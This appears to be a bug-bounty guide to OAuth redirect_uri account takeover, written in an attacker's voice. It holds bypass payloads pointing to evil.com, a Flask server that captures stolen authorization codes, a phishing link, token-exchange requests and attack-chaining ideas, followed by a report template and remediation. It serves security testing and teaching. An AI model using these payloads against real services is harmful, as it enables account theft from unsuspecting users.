# 42 - Authentication - OAuth Redirect URI Account Takeover

## Summary

This guide covers OAuth 2.0 redirect URI manipulation attacks. You steal authorization codes and access tokens by injecting arbitrary redirect URIs that the server accepts. The attacker-controlled endpoint captures the auth code, and you exchange it for a full access token, taking over the victim's account.

## Attacker Mindset

"The OAuth handshake trusts me with what to do next. If I control where the auth code goes, I control the account."

OAuth 2.0 flows work like this: the user authenticates with the provider (Google, GitHub, Facebook), and the provider sends an authorization code to a **redirect URI** the client application registered. The attacker's goal is to make the provider send that code to a URI the attacker controls instead.

You think in three directions:

1. **Open redirect in the redirect_uri parameter**: The server does not properly validate the `redirect_uri` parameter. You supply `https://evil.com/callback` and the provider sends the auth code there.
2. **Path traversal in redirect_uri**: The server validates the domain but not the path. You use `https://target.com/oauth/callback/../evil.com/` or `https://target.com/oauth/callback?url=https://evil.com`.
3. **State parameter bypass**: The server omits the `state` parameter or accepts requests without it, enabling CSRF-based account linking. You initiate the flow, intercept the code through your own callback, and link the victim's account to your attacker session.

## Impact Amplification Strategy

You maximize impact by targeting high-value OAuth providers:

- Target "Login with Google/GitHub/Slack" integrations where the token grants access to internal tools, cloud consoles, or admin dashboards.
- Target OAuth flows for service accounts that have automated deployment privileges, database access, or payment processing capabilities.
- Combine OAuth theft with session fixation: force a victim to authenticate through your attacker-controlled OAuth flow, then use the resulting session to access their data.

You demonstrate account takeover by logging into the victim's account from your own browser after intercepting their OAuth code.

## Attack Chain

### Step 1: Discover OAuth endpoints

You find OAuth login flows by searching for:

```http
GET /auth/login?provider=google HTTP/1.1
GET /oauth/authorize?client_id=xxx&redirect_uri=yyy&response_type=code
GET /api/v1/auth/google?redirect_uri=yyy
```

You intercept the full authorization URL during a normal login:

```
https://accounts.google.com/o/oauth2/v2/auth?
  client_id=123456.apps.googleusercontent.com&
  redirect_uri=https://target.com/oauth/callback&
  response_type=code&
  scope=email+profile&
  state=abc123
```

### Step 2: Test redirect_uri validation

You modify the `redirect_uri` parameter:

```
https://accounts.google.com/o/oauth2/v2/auth?
  client_id=123456.apps.googleusercontent.com&
  redirect_uri=https://evil.com/steal&
  response_type=code&
  scope=email+profile&
  state=abc123
```

If the provider accepts your redirect URI blithely, you proceed to Step 3. If the provider rejects it, you probe deeper.

### Step 3: Bypass redirect URI validation

You try every variation until one accepts:

- **Subdomain bypass**: `https://eviltarget.com/oauth/callback` -- register domain `eviltarget.com`
- **Path traversal**: `https://target.com/oauth/callback/../../evil.com/`
- **Open redirect on target domain**: `https://target.com/redirect?url=https://evil.com` -- find an open redirect endpoint on the same origin and use it as the redirect URI:
  ```
  redirect_uri=https://target.com/link?to=https://evil.com/capture
  ```
- **Parameter pollution**: `https://target.com/oauth/callback?redirect_uri=https://evil.com`
- **Fragment injection**: `https://target.com/oauth/callback#https://evil.com`
- **Localhost bypass**: `redirect_uri=https://127.0.0.1:9999/steal` -- if the provider treats localhost as trusted
- **Wildcard domain pattern**: `redirect_uri=https://target.com.evil.com/` -- register subdomain on a domain you control

### Step 4: Steal the authorization code

You set up a listener on `https://evil.com/steal`:

```python
from flask import Flask, request
app = Flask(__name__)

@app.route('/steal')
def steal():
    code = request.args.get('code')
    state = request.args.get('state')
    # Log or exfiltrate the code
    open('/tmp/stolen_codes.txt', 'a').write(f'{code} | {state}\n')
    return 'OK', 200

app.run(host='0.0.0.0', port=443, ssl_context=('cert.pem', 'key.pem'))
```

### Step 5: Craft the phishing link

You send the victim a link:

```
https://target.com/auth/login?provider=google&
  redirect_uri=https://evil.com/steal
```

When the victim clicks and authenticates, Google sends the auth code to `https://evil.com/steal?code=4/0AX...`.

### Step 6: Exchange the code for a token

You exchange the stolen code for an access token:

```http
POST /oauth/token HTTP/1.1
Host: oauth2.googleapis.com
Content-Type: application/x-www-form-urlencoded

code=4/0AX...&
client_id=123456.apps.googleusercontent.com&
client_secret=GOCSPX-...&
redirect_uri=https://evil.com/steal&
grant_type=authorization_code
```

### Step 7: Access the victim's resources

You use the access token to call the application's API:

```http
GET /api/v2/user/profile HTTP/1.1
Host: target.com
Authorization: Bearer ya29.a0...
```

You return the victim's email, name, profile picture, and internal user ID. Account takeover is confirmed.

### Step 8: CSRF-based account linking (state bypass)

When the server omits the `state` parameter, or accepts requests without it, you perform a CSRF attack:

1. You initiate an OAuth login for the victim's account at the provider.
2. You send the victim to `https://target.com/oauth/callback?code=ATTACKER_CODE`.
3. The server links the victim's existing session with the attacker's Google account.
4. You log in using your own Google account and access the victim's linked profile.

## CVSS Vector & Score

**CVSS v3.1: 9.3 Critical (AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H)**

- **AV:N** (Network): Attack executes remotely.
- **AC:L** (Low): No specialized conditions required. You manipulate a URL parameter.
- **PR:N** (None): Attack requires no authentication.
- **UI:R** (Required): The victim must click the crafted link. This is the only reason this is not a 10.0.
- **S:C** (Changed): The compromised provider identity impacts the target application's security boundary.
- **C:H** (High): Full account data exposure across the application.
- **I:H** (High): Attacker performs actions as the victim.
- **A:H** (High): Attacker can lock the victim out by changing credentials or unlinking accounts.

## Chaining Opportunities

- **OAuth Redirect + XSS = Silent Code Interception**: Inject XSS into a page that triggers the OAuth flow. The XSS payload reads the auth code from the URL after redirect and exfiltrates it. No user interaction beyond visiting a page.
- **OAuth Redirect + Session Fixation = Persistent Takeover**: Fix the victim's session ID before they authenticate through your OAuth flow. After they authenticate, you share the fixed session ID and access their account without needing to intercept the code.
- **OAuth Redirect + IDOR = Cross-Tenant Access**: Steal a token for a user in one organization, then use IDOR to access resources belonging to another organization that uses the same OAuth provider.
- **OAuth Redirect + JWT None Attack = Persistence**: After stealing the OAuth token, forge a JWT for the same user using the `alg: none` attack, creating a persistent session that outlives the OAuth token's expiration.

Chaining impact: **CVSS 9.6 Critical** -- zero-interaction account takeover with persistent access.

## Report Template

**Summary**: The OAuth 2.0 implementation at `https://target.com/auth/login?provider=google` accepts arbitrary `redirect_uri` values. An attacker sends a victim a crafted link that redirects the authorization code to `https://evil.com/steal`, letting the attacker exchange the code for an access token and take over the victim's account.

**Steps to Reproduce**:

1. You navigated to the application's Google login URL and captured the full OAuth authorization request:
   ```
   https://accounts.google.com/o/oauth2/v2/auth?client_id=123456&redirect_uri=https://target.com/oauth/callback&response_type=code&scope=email+profile
   ```
2. You modified `redirect_uri` to `https://evil.com/steal` and sent the link to a test account.
3. You authenticated with the test account. The provider sent the auth code to `https://evil.com/steal?code=4/0AX...`.
4. You exchanged the stolen code for an access token at `POST https://oauth2.googleapis.com/token`.
5. You called `GET https://target.com/api/v2/user/profile` with `Authorization: Bearer ya29.a0...`.
6. The server returned the victim's email, name, and internal user ID (screenshot attached).

**Impact**: An unauthenticated attacker steals OAuth tokens for any user who clicks a crafted link. This results in full account takeover, data exposure, and the ability to perform actions as the victim.

**Remediation**: Validate `redirect_uri` against a strict allowlist of exact URIs. Reject any URI that does not match exactly. Enforce the `state` parameter with a cryptographically random, session-bound value. Implement PKCE (RFC 7636) for all OAuth flows.

## Business Risk

**Account takeover at scale with zero friction**. A single crafted link compromises any user who clicks it. In a "Login with Google" enterprise app, this exposes internal communications, customer data, financial records, and proprietary business logic. Payout potential: **$15,000-$50,000** depending on user base size. Regulatory risk includes GDPR Article 32 violations for failure to implement state parameter and URI validation.
